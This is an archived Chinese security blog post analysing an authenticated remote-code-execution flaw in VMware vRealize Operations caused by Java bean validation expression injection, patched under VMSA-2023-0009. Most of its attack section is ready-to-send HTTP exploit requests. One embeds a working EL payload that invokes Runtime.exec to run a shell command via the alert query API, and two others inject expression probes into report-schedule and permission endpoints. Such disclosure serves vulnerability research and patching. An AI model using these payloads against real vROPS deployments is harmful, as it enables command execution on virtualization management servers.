---
title: VMware vROPS RCE of java bean | Y4er
author: Y4er
blog_name: Y4er's Blog
blog_url: https://y4er.com/
source_url: https://y4er.com/posts/vmware-vrops-rce-of-java-bean
published_at: '2023-04-12'
archived_at: '2026-12-29'
category: 01-web-security
tags:
- Java
- bean
- RCE
- vROPS
summary: 前言 这个漏洞是看了mrme的文章之后 顺手看了看vROPS，发现也存在这个漏洞，于是有此文，漏洞比较简单，下面简单写一下。这是一个授权后的RCE漏洞。
license: 版权归原作者所有
content_hash: sha256:da808128859c19768fe195e20e650c84a0300f87e063aecad48973d647274948
---

> **原文标题**：VMware vROPS RCE of java bean | Y4er
> **作者 / 博客**：Y4er（[Y4er's Blog](https://y4er.com/)）
> **原文链接**：<https://y4er.com/posts/vmware-vrops-rce-of-java-bean>
> **发布日期**：2023-04-12 ｜ **归档日期**：2026-12-29
> **版权声明**：本文归档仅用于网络安全技术学习与防原链接失效备份，版权归原作者所有。如原作者不希望被收录，请提交 Issue，我们将第一时间移除。

---

[← 全部文章](/posts/)

[代码审计](/categories/%E4%BB%A3%E7%A0%81%E5%AE%A1%E8%AE%A1/)

# VMware vROPS RCE of java bean

前言 这个漏洞是看了mrme的文章之后 顺手看了看vROPS，发现也存在这个漏洞，于是有此文，漏洞比较简单，下面简单写一下。这是一个授权后的RCE漏洞。

Y4er2023年4月12日更新于 2023年12月8日3 分钟阅读

[#Java](/tags/Java/)[#bean](/tags/bean/)[#RCE](/tags/RCE/)[#vROPS](/tags/vROPS/)

文章目录

[前言](#前言)[漏洞分析](#漏洞分析)[总结](#总结)

官方已经发布漏洞补丁 <https://www.vmware.com/security/advisories/VMSA-2023-0009.html> 公开文章

## 前言

这个漏洞是看了mr_me的文章之后 <https://trenchant.io/vmware-workspace-one-access/> 顺手看了看vROPS，发现也存在这个漏洞，于是有此文，漏洞比较简单，下面简单写一下。这是一个授权后的RCE漏洞。

## 漏洞分析

`com.vmware.ops.api.model.validation.AlertQueryValidator`

![image.png](./images/01.webp)

向上回溯，该验证器的注解为AlertQueryValidate

![image.png](./images/02.webp)

该注解被用在`com.vmware.ops.api.model.alerts.AlertQuery`实体类上，找该实体类在哪用到了即可

![image.png](./images/03.webp)

`com.vmware.ops.api.server.controller.AlertControllers.AlertQueryAndManagementController#queryAlert`

```java
public Alert.Alerts queryAlert(@BodyRequest(value = "The alertQuery criteria",required = true,examples = @Example({@ExampleProperty("StubFactory#alertQuery")})) @RequestBody @Valid AlertQuery alertQuery) {
    this.logger.info("Alert query = " + alertQuery);
    return this.alertService.queryForAlerts(alertQuery);
}
```

典中典写法，exp如下

```http
POST /suite-api/api/alerts/query?page=1&pageSize=1000&_no_links=true HTTP/2
Host: 192.168.1.166
Content-Length: 1032
Pragma: no-cache
Cache-Control: no-cache
Sec-Ch-Ua: "Chromium";v="110", "Not A(Brand";v="24", "Google Chrome";v="110"
Dnt: 1
Sec-Ch-Ua-Mobile: ?0
Authorization: vRealizeOpsToken 762927f0-2266-4734-ada9-84fcc4b67feb::c65bf5b6-812f-45e5-bf4e-2ea405c4fca7
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/110.0.0.0 Safari/537.36
Content-Type: application/json
Accept: application/json
Sec-Ch-Ua-Platform: "Windows"
Origin: https://192.168.1.166
Sec-Fetch-Site: same-origin
Sec-Fetch-Mode: cors
Sec-Fetch-Dest: empty
Referer: https://192.168.1.166/suite-api/doc/swagger-ui.html
Accept-Encoding: gzip, deflate
Accept-Language: zh-CN,zh;q=0.9,en-US;q=0.8,en;q=0.7,ga;q=0.6

{
    "compositeOperator": "AND",
    "resource-query": {
        "name": [
            "Windows2017V1M",
            "Windows2018VM"
        ],
        "regex": [
            "\\\\S+-BNA-\\\\S+",
            null
        ],
        "adapterKind": [
            "VMWARE"
        ],
        "resourceKind": [
            "HostSystem"
        ],
        "resourceId": [
            "9400ffc4-8ebb-4c43-a356-dd70b378124b"
        ],
        "statKeyInclusive": true
    },
    "alertImpact": [
        "a${''.getClass().forName('java.lang.Runtime').getMethod('exec',''.getClass()).invoke(''.getClass().forName('java.lang.Runtime').getMethod('getRuntime').invoke(null),'touch /tmp/asd')}"
    ],
    "activeOnly": true,
    "alertCriticality": [
        "CRITICAL",
        "IMMEDIATE",
        "WARNING",
        "INFORMATION"
    ],
    "startTimeRange": {
        "startTime": 1677826944,
        "endTime": 1677836944
    },
    "includeChildrenResources": true,
    "extractOwnerName": false
}
```

![image.png](./images/04.webp)

如此还能找到很多

com.vmware.ops.api.model.validation.ReportScheduleValidator

```http
POST /suite-api/api/reportdefinitions/c5035738-f909-474e-8ae0-4c5429ff384f/schedules?_no_links=true HTTP/2
Host: 192.168.1.166
Content-Length: 477
Sec-Ch-Ua: "Chromium";v="110", "Not A(Brand";v="24", "Google Chrome";v="110"
Dnt: 1
Sec-Ch-Ua-Mobile: ?0
Authorization: vRealizeOpsToken 762927f0-2266-4734-ada9-84fcc4b67feb::65e1c585-1111-473b-884d-f022cd1b8e06
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/110.0.0.0 Safari/537.36
X-Vrealizeops-Api-Timezone: GMT
Content-Type: application/json
Accept: application/json
Sec-Ch-Ua-Platform: "Windows"
Origin: https://192.168.1.166
Sec-Fetch-Site: same-origin
Sec-Fetch-Mode: cors
Sec-Fetch-Dest: empty
Referer: https://192.168.1.166/suite-api/doc/swagger-ui.html
Accept-Encoding: gzip, deflate
Accept-Language: zh-CN,zh;q=0.9,en-US;q=0.8,en;q=0.7,ga;q=0.6

{
  "reportDefinitionId" : "63925ab5-5dd8-4b6d-b50b-1f9e2936e91f",
  "resourceId" : [ "5715b47f-ebf6-4d58-a2f7-019fb8506a78" ],
  "traversalSpec" : {
    "name" : "Traversal spec name",
    "rootAdapterKindKey" : "VMWARE",
    "rootResourceKindKey" : "VM",
    "adapterInstanceAssociation" : false
  },
  "startDate" : "4/30/15 ${99-2}",
  "reportScheduleType" : "WEEKLY",
  "daysOfTheWeek" : [ "SUNDAY", "MONDAY" ],
  "startHour" : 1,
  "startMinute" : 0,
  "recurrence" : 2
}
```

![image.png](./images/05.webp)

com.vmware.ops.api.model.validation.RolePermissionValidator

```http
PUT /suite-api/api/auth/users/5c57c63e-bc16-4f81-9309-5d7f1369bfe7/permissions?_no_links=true HTTP/2
Host: 192.168.1.166
Content-Length: 88
Sec-Ch-Ua: "Chromium";v="110", "Not A(Brand";v="24", "Google Chrome";v="110"
Dnt: 1
Sec-Ch-Ua-Mobile: ?0
Authorization: vRealizeOpsToken 762927f0-2266-4734-ada9-84fcc4b67feb::65e1c585-1111-473b-884d-f022cd1b8e06
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/110.0.0.0 Safari/537.36
Content-Type: application/json
Accept: application/json
Sec-Ch-Ua-Platform: "Windows"
Origin: https://192.168.1.166
Sec-Fetch-Site: same-origin
Sec-Fetch-Mode: cors
Sec-Fetch-Dest: empty
Referer: https://192.168.1.166/suite-api/doc/swagger-ui.html
Accept-Encoding: gzip, deflate
Accept-Language: zh-CN,zh;q=0.9,en-US;q=0.8,en;q=0.7,ga;q=0.6

{"traversal-spec-instances":[{"adapterKind":"a${99-12}"},{"adapterKind":"a${99-12}"}]}
```

![image.png](./images/06.webp)

## 总结

捡的漏洞罢了

文笔垃圾，措辞轻浮，内容浅显，操作生疏。不足之处欢迎大师傅们指点和纠正，感激不尽。

[← 上一篇**Python pth文件写入getshell**](/posts/python-pth-file-write-getshell/)

[下一篇 →**VMware vROPS 文件读取到反序列化RCE**](/posts/vmware-vrops-fileread-to-rce/)

Continue reading

## 相关文章

[代码审计](/categories/%E4%BB%A3%E7%A0%81%E5%AE%A1%E8%AE%A1/)2023年4月12日4 分钟阅读

## [VMware vROPS 文件读取到反序列化RCE](/posts/vmware-vrops-fileread-to-rce/)

配置调试 修改/opt/vmware/etc/vmware-vcops-firewall.conf配置文件，修改加上自己的端口然后vmware-vcops-firewall restart开防火墙。

[#vROPS](/tags/vROPS/)[#RCE](/tags/RCE/)[#反序列化](/tags/%E5%8F%8D%E5%BA%8F%E5%88%97%E5%8C%96/)[#Java](/tags/Java/)

[→](/posts/vmware-vrops-fileread-to-rce/)

[代码审计](/categories/%E4%BB%A3%E7%A0%81%E5%AE%A1%E8%AE%A1/)2023年6月8日4 分钟阅读

## [VMware VRealize Network Insight 命令注入和目录穿越及补丁绕过](/posts/vmware-vrealize-network-insight-command-inject-and-directory-traversal/)

本文分为两部分，前半部分主要是对VMSA-2022-0031的分析，后半部分是我挖的补丁绕过，官方公告是VMSA-2023-0012。

[#vRNI](/tags/vRNI/)[#Java](/tags/Java/)[#RCE](/tags/RCE/)

[→](/posts/vmware-vrealize-network-insight-command-inject-and-directory-traversal/)

[代码审计](/categories/%E4%BB%A3%E7%A0%81%E5%AE%A1%E8%AE%A1/)2023年6月8日4 分钟阅读

## [Nacos Hessian 反序列化 RCE](/posts/nacos-hessian-rce/)

漏洞概述 由于7848端口采用hessian协议传输数据，反序列化未设置白名单导致存在RCE漏洞。

[#nacos](/tags/nacos/)[#Java](/tags/Java/)[#RCE](/tags/RCE/)

[→](/posts/nacos-hessian-rce/)
